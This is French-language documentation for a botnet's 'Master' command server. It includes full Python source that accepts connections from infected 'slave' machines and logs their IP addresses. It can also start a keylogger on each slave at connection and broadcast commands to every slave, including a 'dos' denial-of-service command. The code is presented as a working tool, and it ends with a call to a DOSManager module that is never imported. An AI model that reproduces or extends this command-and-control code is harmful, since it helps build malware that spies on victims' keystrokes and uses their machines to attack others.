## Master

Le fichier Master est le “main” du programme serveur, servant à récupérer les informations envoyées par les Slaves et à envoyer des instructions à tous ses Slaves. Il contient donc des fonctions basiques permettant d'écouter et de communiquer avec les machines esclaves

Tout d'abord, voici le fichier Master.py dans son entièreté:

<details>
  <summary>Master.py</summary>

  ```python
import socket
import threading

from managers import CommandsManager, CommunicationManager, ConfigManager
from objects import Connection

HOST = '192.168.0.17'
PORT = 60000

srv_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
srv_sock.bind((HOST, PORT))
srv_sock.listen()

ConfigManager.set_config()


def sender():
    while True:
        msg = input(">>")
        if not msg:
            break
        if CommandsManager.is_valid(msg):
            CommandsManager.server_read_command(msg)
            Connection.Connection.send_all(msg)


# Info over multiple client listening: https://stackoverflow.com/questions/10810249/python-socket-multiple-clients
def client_listener():
    print("Listening to clients...")
    while True:
        # We accept any connection
        cli_sock, addr = srv_sock.accept()
        if cli_sock and addr:
            print("Connected to", addr)
            # We instantiate a new connection which will be automatically registered
            Connection.Connection(cli_sock, addr).send_message("Connected")
            if ConfigManager.save_ip:
                CommunicationManager.save_connection(addr[0])
            if ConfigManager.key_logger_on_startup:
                Connection.Connection(cli_sock, addr).send_message("start log")


threading.Thread(target=sender).start()
client_listener()

DOSManager.initialize_dos()

  ```
  
</details>

Il y a donc 2 fonctions principales qui seront expliquées

***

### client_listener()

client_listener() a comme but de continuellement (d'où le while True) écouter, accepter et enregistrer les connexions établies avec les Slaves

```python
cli_sock, addr = srv_sock.accept()
```

cette ligne nous permet de récupérer le socket et l'adresse de la machine maintenant esclave. En vérifiant l'existence des deux variables cli_sock et addr, on peut déterminer si une nouvelle machine s'est connectée

```python
Connection.Connection(cli_sock, addr).send_message("Connected")
```

Via l'utilisation d'un objet appelé Connection, on enregistre la connexion établie afin de faciliter la communication avec le nouvel esclave. L'explication sur Connection est donnée ailleurs dans la partie 'Objects'

```python
if ConfigManager.save_ip:
    CommunicationManager.save_connection(addr[0])

if ConfigManager.key_logger_on_startup:
    Connection.Connection(cli_sock, addr).send_message("start log")
```

Ces lignes sont assez faciles à comprendre car les variables parlent plutôt d'elles-mêmes: Des actions sont prises en fonction de ce qui a été écris dans le fichier de configuration, à savoir si il faut immédiatement démarrer le key logger du nouveau Slave ainsi que sauvegarder son adresse ip dans le fichier connection_data.txt (via la fonction save_connection(ip) de CommunicationManager)

### sender()

Cette fonction permet d'envoyer des messages aux esclaves aussi longtemps que le Master est en fonction

```python
if CommandsManager.is_valid(msg):
    CommandsManager.server_read_command(msg)
    Connection.Connection.send_all(msg)
```

Le if-statement permet d'évaluer si la commande tapée par l'utilisateur est valide, en la comparant à toutes les commandes possiblement émise par le serveur, avant de l'envoyer à tous ses esclaves

Toutes les évaluations de commandes passent par le CommandsManager, centralisant la gestion des commandes

La 2e ligne permet de lire et évaluer la commande coté serveur, prenant action sur celle-ci si nécessaire (pour la commande 'dos' par example)

La 3e ligne, Connection.Connection.send_all(msg), utilise une méthode static pour envoyer la commande à tous les esclaves enregistrés, simplifiant la compréhension du code et améliorant la réutilisation de celui-ci